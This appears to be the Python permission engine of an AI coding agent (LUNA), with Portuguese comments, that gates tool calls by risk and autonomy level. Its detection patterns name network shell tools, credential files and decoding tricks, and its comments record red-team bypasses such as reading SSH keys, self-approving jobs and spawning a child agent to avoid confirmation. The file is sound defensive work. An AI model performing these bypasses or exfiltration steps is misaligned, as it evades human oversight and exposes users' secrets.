"""Motor de permissões. Decide ALLOW/CONFIRM/DENY para cada chamada de tool,
em função do risco efetivo e do nível de autonomia. Preserva o modelo do fase4b
(decisão por side-effects; nunca root/destrutivo/externo sem confirmação).

Princípio (autonomia STANDARD, default):
  - encadeia READ_ONLY
  - corre SAFE_WRITE local (ler/editar/criar dentro do projeto) sem parar
  - PARA e confirma antes de: externo, destrutivo, privilegiado, apagar,
    instalar/remover software, mexer em firewall/rede, credenciais/secrets.

Friction minimization (missão AI Workstation): dentro do workspace autorizado
pela task, EDITAR um ficheiro existente NÃO pede confirmação — a task já
estabeleceu a autorização ("corrige este projecto" autoriza escrever nele).
A barreira real de confinamento é: escrever FORA do workspace é CONFIRM
(project-escape guard). Confirmação contínua de operação por operação dentro
do projeto é fricção artificial e foi removida.
"""
from __future__ import annotations

import re
from dataclasses import dataclass
from pathlib import Path
from typing import Optional

from .contracts import Autonomy, Decision, RiskLevel
from .routing import is_informational
from .tools import _WRAPPER, ToolSpec, _escapa, _escreve, _segmentos, effective_risk


@dataclass
class PolicyResult:
    decision: Decision
    risk: RiskLevel
    reason: str
    # CONFIRM que só um humano pode aprovar: --yes não conta como aprovação
    human_only: bool = False


# risco -> exige confirmação em autonomia STANDARD
_CONFIRM_STANDARD = {RiskLevel.PRIVILEGED, RiskLevel.DESTRUCTIVE, RiskLevel.EXTERNAL}

# Proveniência em AUTONOMOUS: destinos de rede e caminhos fora do workspace
# têm de vir do pedido do utilizador (o único texto confiável da task).
_DESTINO = re.compile(r'[a-z][a-z0-9+.-]*://([^\s/:?#@]+@)?([^\s/:?#\'"]+)'
                      r'|[\w.+-]+@([\w-]+(?:\.[\w-]+)*\.[a-z][\w-]*)'
                      r'|\b(\d{1,3}(?:\.\d{1,3}){3})\b'
                      r'|/dev/(?:tcp|udp)/([^/\s]+)', re.I)
_NET_ARG = re.compile(r'\b(?:ssh|nc|ncat|netcat|telnet|sftp)\s+(?:-\S+\s+)*([^\s;&|<>-]\S*)', re.I)
_TRANSFERE = re.compile(r'\b(?:curl|wget|scp|rsync|sftp)\b', re.I)
_OPACO = re.compile(r'\$|`|base64|xxd|\\x[0-9a-f]{2}|printf', re.I)
# capacidade de rede sem ser um cliente de rede reconhecido por _EXTERNAL
# (verifier: `python3 -c "socket…connect(('evil',80))"`, `cat x > /dev/tcp/h/p`)
_REDE = re.compile(r'/dev/(?:tcp|udp)/|\bsocket\b|urllib|\brequests\.|http\.client|httpx'
                   r'|aiohttp|\bfetch\(|net/http|IO::Socket|Net::|\bopen-uri\b|smtplib', re.I)
# destino implícito (remote/registry configurado): o pedido tem de nomear a
# acção de saída, ou cada pacote que entra (código de terceiros que corre aqui)
_SAIDA = re.compile(r'\b(?:git\s+push|(?:docker|podman|buildah)\s+(?:image\s+)?push'
                    r'|(?:npm|cargo|uv)\s+publish|twine\s+upload'
                    r'|gh\s+(?:release|repo|gist|pr|issue)\s+create'
                    r'|(?:aws\s+s3|gsutil|rclone)\s+(?:cp|sync|mv|rsync|copy|move)|az\s+storage)\b', re.I)
_INSTALA = re.compile(r'\b(?:pip[\d.]*\s+(?:-\S+\s+)*install|pipx\s+install|npm\s+(?:i|install|add)'
                      r'|yarn\s+add|pnpm\s+(?:add|install|i)|uv\s+(?:add|tool\s+install|pip\s+install)'
                      r'|cargo\s+install|gem\s+install|go\s+(?:install|get)|ollama\s+pull'
                      r'|helm\s+install)\b([^;&|]*)', re.I)
# Closeout §12: `cat ~/.ssh/id_ed25519 > chave.txt` corria sem confirmação em
# AUTONOMOUS (o caminho vinha do pedido) e em STANDARD (leitura + escrita local).
# Armazéns de credenciais pedem sempre confirmação humana, em qualquer modo.
# Este gate é lexical e apanha o caminho LITERAL (read_file, `cat ~/.ssh/id_*`).
# O glob/expansão que escapa ao parser (`cat ~/.s*/id*`) é fechado
# estruturalmente noutra camada: em `run`, as credential stores são sombreadas
# na mount namespace do sandbox (tools._cred_blanks), pelo que a leitura falha ao
# nível do kernel qualquer que seja a forma do caminho (PHASE A.1, 2026-09-30).
# Heurístico: descodificação em runtime de argumentos (base64, hex, \x, rot13, chr()).
_DESCODIFICA = re.compile(r'b64decode|base64\s+(?:-\w*d|--decode)|xxd\s+-\w*r|\\x[0-9a-f]{2}'
                          r'|fromhex|unhexlify|codecs\.decode|rot_?13|\bchr\(|\batob\('
                          r'|openssl\b[^|;&\n]*\s-d\b|Buffer\.from\([^)]*[\'"](?:base64|hex)|\bpack\W+H\*', re.I)
_CREDENCIAIS = re.compile(r'(?<![\w-])\.(?:ssh|gnupg|aws|azure|kube|password-store|netrc|pgpass'
                          r'|git-credentials|pypirc)(?![\w.-])|\bid_(?:rsa|ed25519|ecdsa|dsa)\b'
                          r'|/etc/(?:g?shadow|sudoers)\b'
                          # `.env` real (`.env`, `.env.local`, `.env.production`, ...) exige
                          # confirmação; `.env.example/.sample/.template/.dist` não têm segredo
                          # (mesma exclusão de routing.py §43, FASE 3 ciclo 2).
                          r'|(?<![\w.])\.env\b(?!\.(?:example|sample|template|dist)\b)',
                          re.I)
_FORA = re.compile(r'(?:^|(?<=[\s=:(<>,]))(?:~|/)\S*|\S*\.\.\S*')


# `/dev/block/M:m` e `/dev/char/1:1` (= /dev/mem) são aliases dos mesmos nós
_BLOCO = re.compile(r"/dev/(?:nvme|sd|mmcblk|hd|vd|xvd|md|dm-|mapper/|disk/|block/|char/|loop|nbd|zram|sr\d|k?mem\b|port\b)")
# só metadados do dispositivo, nunca o conteúdo (`od -c /dev/sda` lê o disco)
_BLOCO_METADADOS = re.compile(r"\s*(?:lsblk|df|ls|stat|findmnt)\b")

# Aprovação de um job é autoridade do OPERADOR humano, não do agente (M37,
# blocker 2). O fluxo legítimo é o dono a correr `ai job approve <id>` no seu
# terminal — que nunca passa por esta policy. Só o AGENTE, ao tentar aprovar-se
# a si próprio via `run()` (`ai job approve`, `agent.cli job approve`, ou a
# flag `AI_JOB_APPROVE=1` que o worker lê como aprovação), cai aqui: CONFIRM
# human_only, portanto `--yes` não a fabrica e um worker desanexado sem TTY
# difere em vez de executar.
_JOB_APROVACAO = re.compile(r'\bAI_JOB_APPROVE\b|\bjob\s+approve\b', re.I)
# Red team §34 (2026-10-08): `AI_STATE=./s ai "..." --autonomy autonomous --yes` dentro
# de um run lançava um agente-filho com policy e autonomia escolhidas pelo pai, SAFE_WRITE
# e ALLOW em STANDARD; o filho chegava à rede (curl com destino no SEU pedido) sem a
# confirmação que o pai exigiria. Lançar a própria LUNA é decisão do operador humano.
_LUNA_CLI = re.compile(r'\bagent(?:\.cli\b|/cli\.py\b)')
_PYTHON = re.compile(r'\b(?:python[\d.]*|pypy\d*)\b')
_LUNA_EXE = re.compile(r'(?:^|/)(?:ai|luna)$')
_SHELL_C = re.compile(r'(?:^|/)(?:ba|z|da|k|fi)?sh$')
# `_segmentos` só corta em ;|&&||; a shell também separa comandos aqui
_LUNA_SEP = re.compile(r'\n|&|[(){}!`]|\$\(')
_REDIRECCAO = re.compile(r'\d*[<>]{1,2}&?\s*[^\s<>]+')
_RESERVADAS = {"if", "then", "else", "elif", "fi", "do", "done", "while", "until",
               "for", "in", "case", "esac", "function", "select", "time", "alias"}


def _invoca_luna(cmd: str) -> bool:
    """Aviso precoce: algum comando da cadeia executa o CLI da LUNA, também atrás
    de atribuições, wrappers, palavras reservadas, redirects e `sh -c`. Não é
    exaustivo; a garantia é o CLI recusar arrancar debaixo de um run
    (`cli._lancada_por_um_run`)."""
    if _LUNA_CLI.search(cmd) and _PYTHON.search(cmd):
        return True
    for seg in _segmentos(cmd)[1]:
        for parte in _LUNA_SEP.split(seg):
            toks = _REDIRECCAO.sub(" ", parte).split()
            if any(_LUNA_EXE.search(t.split("=", 1)[1]) for t in toks
                   if re.fullmatch(r'[\w.-]+=\S+', t)):
                return True   # `alias q=ai`, `X=ai; $X run`
            if toks[:2] in (["command", "-v"], ["command", "-V"]):
                continue
            embrulhado = False
            while toks and (re.fullmatch(r'\w+=\S*', toks[0]) or toks[0] in _RESERVADAS
                            or _WRAPPER.match(toks[0]) or _SHELL_C.search(toks[0])
                            or toks[0].startswith("-") or toks[0].isdigit()):
                embrulhado = embrulhado or bool(_WRAPPER.match(toks[0]))
                toks = toks[1:]
            if toks and _LUNA_EXE.search(toks[0]):
                return True
            # `exec -a x ai`, `env -u X ai`, `xargs -a f ai`, `find . -exec ai \;`
            if (embrulhado or "-exec" in toks or "-execdir" in toks) and \
                    any(_LUNA_EXE.search(t) for t in toks):
                return True
    return False


def _verbos_saida(cmd: str) -> tuple:
    """Palavras que, no pedido, autorizam esta saída: o verbo (push/publish) ou,
    em gh e nos clientes de storage, o objecto/serviço nomeado."""
    c = cmd.lower().split()
    if "push" in c:
        return ("push",)
    if "publish" in c or "upload" in c:
        return ("publish", "publica", "upload")
    return (c[1],) if c[0] == "gh" else (c[0], c[0] + " " + c[1])


def _menciona(pedido: str, alvo: str, caminho: bool = False) -> bool:
    """`alvo` aparece no pedido como token inteiro, não como substring: o
    destino é escolhido por quem propõe a acção, e `ample.com` é substring de
    `example.com`. Num caminho, um prefixo também não conta (`/tmp/a` ≠ `/tmp/a/b`)."""
    fim = r"(?![\w-]|[./]\w)" if caminho else r"(?![\w-]|\.\w)"
    return re.search(r"(?<![\w.-])" + re.escape(alvo.lower()) + fim, pedido) is not None


class PolicyEngine:
    def __init__(self, allow_external: bool = False):
        self.allow_external = allow_external

    def _task_created(self, spec: ToolSpec, args: dict, wd: Optional[Path],
                      task=None) -> bool:
        """True se o alvo do delete foi CRIADO por write_file nesta mesma task
        (ficheiro de trabalho da task: reorganizar/apagar é operação normal,
        não destruição de dados do utilizador)."""
        if spec.name != "delete" or task is None or not wd:
            return False
        try:
            raw = str(args.get("path", ""))
            base = wd.resolve()
            p = (base / raw).resolve() if not raw.startswith("/") else Path(raw).resolve()
            escritos = set()
            for s in task.steps:
                if s.tool == "write_file" and s.ok:
                    w = str(s.args.get("path", ""))
                    escritos.add((base / w).resolve() if not w.startswith("/") else Path(w).resolve())
            if not p.is_dir():
                return p in escritos
            # pasta: só se estiver dentro do workspace (nunca o próprio) e TODOS
            # os ficheiros nela tiverem sido escritos por esta task. Antes bastava
            # a task ter escrito um ficheiro qualquer: `delete(".")` passava.
            if base not in p.parents:
                return False
            ficheiros = [f.resolve() for f in p.rglob("*") if not f.is_dir() or f.is_symlink()]
            return bool(ficheiros) and all(f in escritos for f in ficheiros)
        except OSError:
            return False

    def _outside_workspace(self, spec: ToolSpec, args: dict, wd: Optional[Path]) -> bool:
        """Escrita para FORA do working_directory da task. A task autorizou trabalho
        DENTRO do projeto; fora dele a alteração deixa de estar coberta pela
        autorização da task -> confirma. Symlinks resolvidos; caminho inexistente
        (ficheiro novo) é resolvido via parent."""
        if spec.name not in ("write_file", "delete") or not wd:
            return False
        try:
            base = wd.resolve()
            raw = str(args.get("path", ""))
            p = (base / raw).resolve() if not raw.startswith("/") else Path(raw).resolve()
            target = p if p.exists() else p.parent
            return base != target and base not in target.parents
        except OSError:
            return False

    def _informational_overwrite(self, spec: ToolSpec, args: dict, wd: Optional[Path],
                                 task=None) -> bool:
        """write_file que sobrescreve um ficheiro pré-existente numa task cujo
        pedido é só informativo. Smoke real 2026-09-24: `ai --cap security
        "explica o que é SHA-256"` em ~/ai fez o planner sobrescrever
        .claude/NOTAS.md (715 linhas -> 1). Uma pergunta não autoriza editar o
        projecto; ficheiro já escrito por esta task não conta como pré-existente.
        `run` com escrita explícita (redirect/tee/cp/mv/sed -i...) confirma sempre:
        o alvo não é resolúvel de forma fiável a partir do comando."""
        if spec.name not in ("write_file", "run") or task is None or not wd:
            return False
        if not is_informational(getattr(task, "request", "")):
            return False
        if spec.name == "run":
            return _escreve(str(args.get("command", "")))
        try:
            base = wd.resolve()

            def _abs(raw: str) -> Path:
                return (base / raw).resolve() if not raw.startswith("/") else Path(raw).resolve()

            p = _abs(str(args.get("path", "")))
            if not p.is_file():
                return False
            return not any(s.tool == "write_file" and s.ok
                           and _abs(str(s.args.get("path", ""))) == p for s in task.steps)
        except OSError:
            return False

    def _sem_origem_no_pedido(self, spec: ToolSpec, args: dict, risk: RiskLevel,
                              wd: Optional[Path], task) -> str:
        """Primeiro alvo externo da acção que o pedido do utilizador não nomeia
        ('' se todos vêm do pedido). EXTERNAL: destinos de rede (URL, host, IP,
        email) em qualquer argumento; destino opaco ($, backticks, base64) nunca
        se ancora. `run` PRIVILEGED/DESTRUCTIVE: caminhos fora do workspace.
        Determinístico: o que o modelo diz sobre a acção não entra aqui."""
        if risk.rank < RiskLevel.PRIVILEGED.rank:
            return ""
        pedido = str(getattr(task, "request", "") or "").lower()

        def _escalares(v):
            if isinstance(v, dict):
                v = list(v.values())
            if isinstance(v, (list, tuple)):
                return " ".join(_escalares(x) for x in v)
            return str(v) if isinstance(v, (str, int, float)) else ""
        texto = _escalares(args)
        if spec.name == "run":
            texto = texto.replace("'", "").replace('"', "")
        rede = risk == RiskLevel.EXTERNAL or (spec.name == "run" and _REDE.search(texto))
        if rede:
            if spec.name == "run" and _OPACO.search(texto):
                return "destino externo opaco"
            alvos = [next(g for g in m.groups()[1:] if g) for m in _DESTINO.finditer(texto)]
            alvos += [m.group(1).split("@")[-1] for m in _NET_ARG.finditer(texto)]
            if spec.name == "run" and not alvos and (_TRANSFERE.search(texto) or _REDE.search(texto)):
                return "destino externo não identificado"
            for alvo in alvos:
                if not _menciona(pedido, alvo):
                    return f"destino externo {alvo!r}"
        if spec.name == "run":
            for m in _SAIDA.finditer(texto):
                if not any(_menciona(pedido, v) for v in _verbos_saida(m.group(0))):
                    return f"saída implícita {m.group(0)!r}"
        if spec.name == "run" and risk == RiskLevel.EXTERNAL:
            for m in _INSTALA.finditer(texto):
                toks = m.group(1).split()
                for i, tok in enumerate(toks):
                    ficheiro = i and toks[i - 1] in ("-r", "-c", "-e", "--requirement",
                                                    "--constraint", "--editable")
                    if (ficheiro or tok.startswith(("-", ".", "/"))
                            or (wd is not None and (Path(wd) / tok).exists())):
                        continue
                    nome = re.split(r"[<>=!~\[;]|@(?=[^/]*$)", tok)[0].lower()
                    if nome and not _menciona(pedido, nome):
                        return f"pacote {tok!r}"
        if spec.name == "run" and _escapa(texto, wd):
            if "$" in texto or "`" in texto:
                return "caminho fora do workspace por expansão do shell"
            for tok in [m.group(0) for m in _FORA.finditer(texto)
                        if not (m.group(0).startswith("//") and texto[m.start() - 1:m.start()] == ":")] + re.findall(r"[^\s;&|<>=]*/\S*", texto):
                if ((tok.startswith("/dev/") and not _BLOCO.match(tok)) or "://" in tok or not _escapa(tok, wd)
                        or _menciona(pedido, tok, caminho=True)):
                    continue
                return f"caminho fora do workspace {tok!r}"
        return ""

    def decide(self, spec: ToolSpec, args: dict, autonomy: Autonomy,
               wd: Optional[Path] = None, task=None) -> PolicyResult:
        risk = effective_risk(spec, args, wd)
        # O executor (`ToolContext.resolve`) recusa write_file/delete fora do
        # working directory em qualquer modo: ALLOW/CONFIRM aqui era um audit
        # trail a dizer o contrário do que acontece.
        if self._outside_workspace(spec, args, wd):
            return PolicyResult(Decision.DENY, risk,
                                "caminho fora do projeto: o executor recusa escrever/apagar fora do workspace")
        m = _CREDENCIAIS.search(" ".join(str(v) for v in args.values()))
        if m:
            return PolicyResult(Decision.CONFIRM, risk,
                                f"acede a credenciais ({m.group(0)}): exige confirmação em qualquer modo",
                                human_only=True)
        # Closeout §15: um caminho descodificado em runtime (`open(b64decode('L3Jv...'))`,
        # `base64 -d | xargs cat`) não é visível a _CREDENCIAIS nem a _escapa, em
        # nenhum modo. Descodificação num `run` não se ancora: confirmação humana.
        # Escrita num dispositivo de bloco real não é trabalho de projecto em
        # nenhum modo; AUTONOMOUS deixava passar (`/dev/` saltado como
        # pseudo-ficheiro). Ler o conteúdo também não (`od -c /dev/sda`,
        # `strings /dev/nvme0n1p2`: READ_ONLY desde opevo 2026-10-06); metadados
        # em leitura (`lsblk /dev/sda`) não são abrangidos.
        if spec.name == "run" and any(
                _BLOCO.search(s) and not (risk == RiskLevel.READ_ONLY and _BLOCO_METADADOS.match(s))
                for s in _segmentos(str(args.get("command", "")))[1]):
            return PolicyResult(Decision.CONFIRM, risk,
                                "dispositivo de bloco: exige confirmação em qualquer modo",
                                human_only=True)
        if spec.name == "run" and _DESCODIFICA.search(str(args.get("command", ""))):
            return PolicyResult(Decision.CONFIRM, risk,
                                "argumento opaco (descodificado em runtime): exige confirmação",
                                human_only=True)
        if spec.name == "run" and _JOB_APROVACAO.search(str(args.get("command", ""))):
            return PolicyResult(Decision.CONFIRM, risk,
                                "aprovar um job é autoridade do operador humano: o agente não a "
                                "fabrica com --yes nem via run()",
                                human_only=True)
        if spec.name == "run" and _invoca_luna(str(args.get("command", ""))):
            return PolicyResult(Decision.CONFIRM, risk,
                                "lança a própria LUNA (agente-filho com policy e autonomia "
                                "próprias): exige confirmação humana em qualquer modo",
                                human_only=True)

        # AUTONOMOUS (opt-in explícito): corre tudo, sem parar, excepto o que
        # sai do workspace sem vir do pedido do utilizador. Uma skill, documento,
        # memória ou output de tool pode PROPOR um destino; não o autoriza.
        if autonomy == Autonomy.AUTONOMOUS:
            sem_origem = self._sem_origem_no_pedido(spec, args, risk, wd, task)
            if sem_origem:
                return PolicyResult(Decision.CONFIRM, risk,
                                    f"autonomia não cobre {sem_origem}: não vem do pedido do utilizador")
            return PolicyResult(Decision.ALLOW, risk, "autonomia total (opt-in)")

        # CAUTIOUS: só READ_ONLY corre sozinho; tudo com efeito confirma.
        if autonomy == Autonomy.CAUTIOUS:
            if risk == RiskLevel.READ_ONLY:
                return PolicyResult(Decision.ALLOW, risk, "read-only")
            return PolicyResult(Decision.CONFIRM, risk, f"autonomia cautelosa: {risk.value} exige confirmação")

        # STANDARD (default)
        if risk == RiskLevel.READ_ONLY:
            return PolicyResult(Decision.ALLOW, risk, "read-only")
        if risk == RiskLevel.SAFE_WRITE:
            if self._informational_overwrite(spec, args, wd, task):
                return PolicyResult(Decision.CONFIRM, risk,
                                    "pedido informativo não autoriza sobrescrever ficheiro existente")
            return PolicyResult(Decision.ALLOW, risk,
                                "escrita local não destrutiva (dentro do workspace)")
        if risk in _CONFIRM_STANDARD:
            # fricção zero para ficheiros de trabalho criados pela PRÓPRIA task
            if risk == RiskLevel.DESTRUCTIVE and self._task_created(spec, args, wd, task):
                return PolicyResult(Decision.ALLOW, risk,
                                    "apaga ficheiro criado por esta task (operação normal)")
            return PolicyResult(Decision.CONFIRM, risk,
                                f"{risk.value}: exige confirmação explícita")
        # fallback fail-closed
        return PolicyResult(Decision.CONFIRM, risk, "risco desconhecido: confirma por segurança")
